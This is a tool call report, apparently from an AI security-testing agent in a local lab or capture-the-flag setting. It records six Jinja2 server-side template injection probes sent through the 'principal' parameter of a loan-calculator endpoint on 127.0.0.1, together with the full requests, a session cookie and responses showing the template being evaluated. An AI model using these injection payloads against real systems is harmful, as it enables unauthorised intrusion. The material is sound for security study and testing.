# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MrF6jR1ANPb2EgQHM7p7nVaGUr
- **Identifier**: ssti_char_manipulation

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 1
delay-seconds: 0
form: {}
fuzztag: true
headers:
    Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg
https: auto
max-body-size: 4096
max-requests: 6
method: GET
query:
    payment: "100"
    principal: '{{params::row(v1)}}'
    term: "60"
redirect-times: 3
runtime_id: ac98b3e4-18a3-4352-8360-a861a714933a
timeout: 10
url: http://127.0.0.1:32859/total_loan_payments
variables:
    v1:
        - '{%print(lipsum|string|list|length)%}'
        - '{%print(1234|string|last)%}'
        - '{%print(lipsum|string|first)%}'
        - '{%print(1234|string|lower)%}'
        - '{%print(lipsum|string|upper)%}'
        - '{%print(lipsum|string|reverse)%}'
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 131,
      "duration_ms": 13,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/total_loan_payments?payment=100\u0026principal=%7B%25print%28lipsum%7Cstring%7Clist%7Clength%29%25%7D\u0026term=60",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /total_loan_payments?payment=100\u0026principal=%7B%25print%28lipsum%7Cstring%7Clist%7Clength%29%25%7D\u0026term=60 HTTP/1.1\r\nHost: 127.0.0.1:32859\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 345,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 04:50:08 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie,Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 131\r\n\r\n\n        { \"loan_principal\": \"49\" ,\"monthly_payment\": \"100.0\", \"loan_term_amount\": \"60\", \"total_loan_payments\": \"6000.0\" }\n        ",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2832910612.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 04:50:08 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie,Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 131\r\n\r\n\n        { \"loan_principal\": \"49\" ,\"monthly_payment\": \"100.0\", \"loan_term_amount\": \"60\", \"total_loan_payments\": \"6000.0\" }\n        ",
      "response_received": true,
      "response_size": 374,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32859/total_loan_payments?payment=100\u0026principal=%7B%25print%28lipsum%7Cstring%7Clist%7Clength%29%25%7D\u0026term=60"
    },
    {
      "artifact_error": null,
      "body_size": 130,
      "duration_ms": 7,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/total_loan_payments?payment=100\u0026principal=%7B%25print%281234%7Cstring%7Clast%29%25%7D\u0026term=60",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /total_loan_payments?payment=100\u0026principal=%7B%25print%281234%7Cstring%7Clast%29%25%7D\u0026term=60 HTTP/1.1\r\nHost: 127.0.0.1:32859\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 334,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 04:50:08 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie,Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 130\r\n\r\n\n        { \"loan_principal\": \"4\" ,\"monthly_payment\": \"100.0\", \"loan_term_amount\": \"60\", \"total_loan_payments\": \"6000.0\" }\n        ",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-89291858.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 04:50:08 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie,Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 130\r\n\r\n\n        { \"loan_principal\": \"4\" ,\"monthly_payment\": \"100.0\", \"loan_term_amount\": \"60\", \"total_loan_payments\": \"6000.0\" }\n        ",
      "response_received": true,
      "response_size": 373,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32859/total_loan_payments?payment=100\u0026principal=%7B%25print%281234%7Cstring%7Clast%29%25%7D\u0026term=60"
    },
    {
      "artifact_error": null,
      "body_size": 48,
      "duration_ms": 10,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/total_loan_payments?payment=100\u0026principal=%7B%25print%28lipsum%7Cstring%7Cfirst%29%25%7D\u0026term=60",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /total_loan_payments?payment=100\u0026principal=%7B%25print%28lipsum%7Cstring%7Cfirst%29%25%7D\u0026term=60 HTTP/1.1\r\nHost: 127.0.0.1:32859\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 337,
      "request_truncated": false,
      "response": "HTTP/1.1 400 BAD REQUEST\r\nDate: Fri, 04 Dec 2026 04:50:08 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 48\r\n\r\nComputed `loan_principal` value is not a number.",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-617322759.txt",
      "response_preview": "HTTP/1.1 400 BAD REQUEST\r\nDate: Fri, 04 Dec 2026 04:50:08 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 48\r\n\r\nComputed `loan_principal` value is not a number.",
      "response_received": true,
      "response_size": 302,
      "response_truncated": false,
      "status_code": 400,
      "transport_error": null,
      "url": "http://127.0.0.1:32859/total_loan_payments?payment=100\u0026principal=%7B%25print%28lipsum%7Cstring%7Cfirst%29%25%7D\u0026term=60"
    },
    {
      "artifact_error": null,
      "body_size": 133,
      "duration_ms": 11,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/total_loan_payments?payment=100\u0026principal=%7B%25print%281234%7Cstring%7Clower%29%25%7D\u0026term=60",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /total_loan_payments?payment=100\u0026principal=%7B%25print%281234%7Cstring%7Clower%29%25%7D\u0026term=60 HTTP/1.1\r\nHost: 127.0.0.1:32859\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 335,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 04:50:08 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie,Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 133\r\n\r\n\n        { \"loan_principal\": \"1234\" ,\"monthly_payment\": \"100.0\", \"loan_term_amount\": \"60\", \"total_loan_payments\": \"6000.0\" }\n        ",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3470765978.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 04:50:08 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie,Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 133\r\n\r\n\n        { \"loan_principal\": \"1234\" ,\"monthly_payment\": \"100.0\", \"loan_term_amount\": \"60\", \"total_loan_payments\": \"6000.0\" }\n        ",
      "response_received": true,
      "response_size": 376,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32859/total_loan_payments?payment=100\u0026principal=%7B%25print%281234%7Cstring%7Clower%29%25%7D\u0026term=60"
    },
    {
      "artifact_error": null,
      "body_size": 48,
      "duration_ms": 14,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 5,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/total_loan_payments?payment=100\u0026principal=%7B%25print%28lipsum%7Cstring%7Cupper%29%25%7D\u0026term=60",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /total_loan_payments?payment=100\u0026principal=%7B%25print%28lipsum%7Cstring%7Cupper%29%25%7D\u0026term=60 HTTP/1.1\r\nHost: 127.0.0.1:32859\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 337,
      "request_truncated": false,
      "response": "HTTP/1.1 400 BAD REQUEST\r\nDate: Fri, 04 Dec 2026 04:50:08 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 48\r\n\r\nComputed `loan_principal` value is not a number.",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-302716166.txt",
      "response_preview": "HTTP/1.1 400 BAD REQUEST\r\nDate: Fri, 04 Dec 2026 04:50:08 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 48\r\n\r\nComputed `loan_principal` value is not a number.",
      "response_received": true,
      "response_size": 302,
      "response_truncated": false,
      "status_code": 400,
      "transport_error": null,
      "url": "http://127.0.0.1:32859/total_loan_payments?payment=100\u0026principal=%7B%25print%28lipsum%7Cstring%7Cupper%29%25%7D\u0026term=60"
    },
    {
      "artifact_error": null,
      "body_size": 48,
      "duration_ms": 12,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 6,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/total_loan_payments?payment=100\u0026principal=%7B%25print%28lipsum%7Cstring%7Creverse%29%25%7D\u0026term=60",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /total_loan_payments?payment=100\u0026principal=%7B%25print%28lipsum%7Cstring%7Creverse%29%25%7D\u0026term=60 HTTP/1.1\r\nHost: 127.0.0.1:32859\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 339,
      "request_truncated": false,
      "response": "HTTP/1.1 400 BAD REQUEST\r\nDate: Fri, 04 Dec 2026 04:50:08 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 48\r\n\r\nComputed `loan_principal` value is not a number.",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-218678681.txt",
      "response_preview": "HTTP/1.1 400 BAD REQUEST\r\nDate: Fri, 04 Dec 2026 04:50:08 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 48\r\n\r\nComputed `loan_principal` value is not a number.",
      "response_received": true,
      "response_size": 302,
      "response_truncated": false,
      "status_code": 400,
      "transport_error": null,
      "url": "http://127.0.0.1:32859/total_loan_payments?payment=100\u0026principal=%7B%25print%28lipsum%7Cstring%7Creverse%29%25%7D\u0026term=60"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-2140888912.txt",
  "request_completed_count": 6,
  "request_count": 6,
  "request_sent_count": 6,
  "response_received_count": 6,
  "status_code_distribution": {
    "200": 3,
    "400": 3
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 6 requests, concurrent=1 ===
[info] [1/6] http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25print%28lipsum%7Cstring%7Clist%7Clength%29%25%7D&term=60 -> status=200, body=131 bytes, duration=13ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/6] http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25print%281234%7Cstring%7Clast%29%25%7D&term=60 -> status=200, body=130 bytes, duration=7ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/6] http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25print%28lipsum%7Cstring%7Cfirst%29%25%7D&term=60 -> status=400, body=48 bytes, duration=10ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/6] http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25print%281234%7Cstring%7Clower%29%25%7D&term=60 -> status=200, body=133 bytes, duration=11ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [5/6] http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25print%28lipsum%7Cstring%7Cupper%29%25%7D&term=60 -> status=400, body=48 bytes, duration=14ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [6/6] http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25print%28lipsum%7Cstring%7Creverse%29%25%7D&term=60 -> status=400, body=48 bytes, duration=12ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-2140888912.txt
[info] === Batch Request Summary ===
Total: 6, Sent: 6, Responses: 6, Filtered: 0, Transport errors: 0
Status distribution: map[200:3 400:3]

--- Request #1 ---
URL: http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25print%28lipsum%7Cstring%7Clist%7Clength%29%25%7D&term=60
Path: /total_loan_payments?payment=100&principal=%7B%25print%28lipsum%7Cstring%7Clist%7Clength%29%25%7D&term=60
HTTPS: false
Status: 200
Size: 131 bytes
Duration: 13ms
request #1 packet (preview):
GET /total_loan_payments?payment=100&principal=%7B%25print%28lipsum%7Cstring%7Clist%7Clength%29%25%7D&term=60 HTTP/1.1
Host: 127.0.0.1:32859
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2832910612.txt
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:50:08 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 131


        { "loan_principal": "49" ,"monthly_payment": "100.0", "loan_term_amount": "60", "total_loan_payments": "6000.0" }
        

--- Request #2 ---
URL: http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25print%281234%7Cstring%7Clast%29%25%7D&term=60
Path: /total_loan_payments?payment=100&principal=%7B%25print%281234%7Cstring%7Clast%29%25%7D&term=60
HTTPS: false
Status: 200
Size: 130 bytes
Duration: 7ms
request #2 packet (preview):
GET /total_loan_payments?payment=100&principal=%7B%25print%281234%7Cstring%7Clast%29%25%7D&term=60 HTTP/1.1
Host: 127.0.0.1:32859
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-89291858.txt
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:50:08 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 130


        { "loan_principal": "4" ,"monthly_payment": "100.0", "loan_term_amount": "60", "total_loan_payments": "6000.0" }
        

--- Request #3 ---
URL: http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25print%28lipsum%7Cstring%7Cfirst%29%25%7D&term=60
Path: /total_loan_payments?payment=100&principal=%7B%25print%28lipsum%7Cstring%7Cfirst%29%25%7D&term=60
HTTPS: false
Status: 400
Size: 48 bytes
Duration: 10ms
request #3 packet (preview):
GET /total_loan_payments?payment=100&principal=%7B%25print%28lipsum%7Cstring%7Cfirst%29%25%7D&term=60 HTTP/1.1
Host: 127.0.0.1:32859
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-617322759.txt
Response:
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 04:50:08 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 48

Computed `loan_principal` value is not a number.

--- Request #4 ---
URL: http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25print%281234%7Cstring%7Clower%29%25%7D&term=60
Path: /total_loan_payments?payment=100&principal=%7B%25print%281234%7Cstring%7Clower%29%25%7D&term=60
HTTPS: false
Status: 200
Size: 133 bytes
Duration: 11ms
request #4 packet (preview):
GET /total_loan_payments?payment=100&principal=%7B%25print%281234%7Cstring%7Clower%29%25%7D&term=60 HTTP/1.1
Host: 127.0.0.1:32859
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3470765978.txt
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:50:08 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 133


        { "loan_principal": "1234" ,"monthly_payment": "100.0", "loan_term_amount": "60", "total_loan_payments": "6000.0" }
        

--- Request #5 ---
URL: http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25print%28lipsum%7Cstring%7Cupper%29%25%7D&term=60
Path: /total_loan_payments?payment=100&principal=%7B%25print%28lipsum%7Cstring%7Cupper%29%25%7D&term=60
HTTPS: false
Status: 400
Size: 48 bytes
Duration: 14ms
request #5 packet (preview):
GET /total_loan_payments?payment=100&principal=%7B%25print%28lipsum%7Cstring%7Cupper%29%25%7D&term=60 HTTP/1.1
Host: 127.0.0.1:32859
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-302716166.txt
Response:
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 04:50:08 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 48

Computed `loan_principal` value is not a number.

--- Request #6 ---
URL: http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25print%28lipsum%7Cstring%7Creverse%29%25%7D&term=60
Path: /total_loan_payments?payment=100&principal=%7B%25print%28lipsum%7Cstring%7Creverse%29%25%7D&term=60
HTTPS: false
Status: 400
Size: 48 bytes
Duration: 12ms
request #6 packet (preview):
GET /total_loan_payments?payment=100&principal=%7B%25print%28lipsum%7Cstring%7Creverse%29%25%7D&term=60 HTTP/1.1
Host: 127.0.0.1:32859
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-218678681.txt
Response:
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 04:50:08 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 48

Computed `loan_principal` value is not a number.

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /total_loan_payments?payment=100&principal=%7B%25print%28lipsum%7Cstring%7Clist%7Clength%29%25%7D&term=60 | 200 | 131 | 13ms | 
2 | /total_loan_payments?payment=100&principal=%7B%25print%281234%7Cstring%7Clast%29%25%7D&term=60 | 200 | 130 | 7ms | 
3 | /total_loan_payments?payment=100&principal=%7B%25print%28lipsum%7Cstring%7Cfirst%29%25%7D&term=60 | 400 | 48 | 10ms | 
4 | /total_loan_payments?payment=100&principal=%7B%25print%281234%7Cstring%7Clower%29%25%7D&term=60 | 200 | 133 | 11ms | 
5 | /total_loan_payments?payment=100&principal=%7B%25print%28lipsum%7Cstring%7Cupper%29%25%7D&term=60 | 400 | 48 | 14ms | 
6 | /total_loan_payments?payment=100&principal=%7B%25print%28lipsum%7Cstring%7Creverse%29%25%7D&term=60 | 400 | 48 | 12ms | 

[info] multi-packet summary: requests=6, sent=6, responses=6, filtered=0, errors=0, status=map[200:3 400:3]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/21_do_http_request_ssti_char_manipulation/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/21_do_http_request_ssti_char_manipulation/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/21_do_http_request_ssti_char_manipulation/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/21_do_http_request_ssti_char_manipulation/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/21_do_http_request_ssti_char_manipulation/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/21_do_http_request_ssti_char_manipulation/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/21_do_http_request_ssti_char_manipulation/manifest.json)
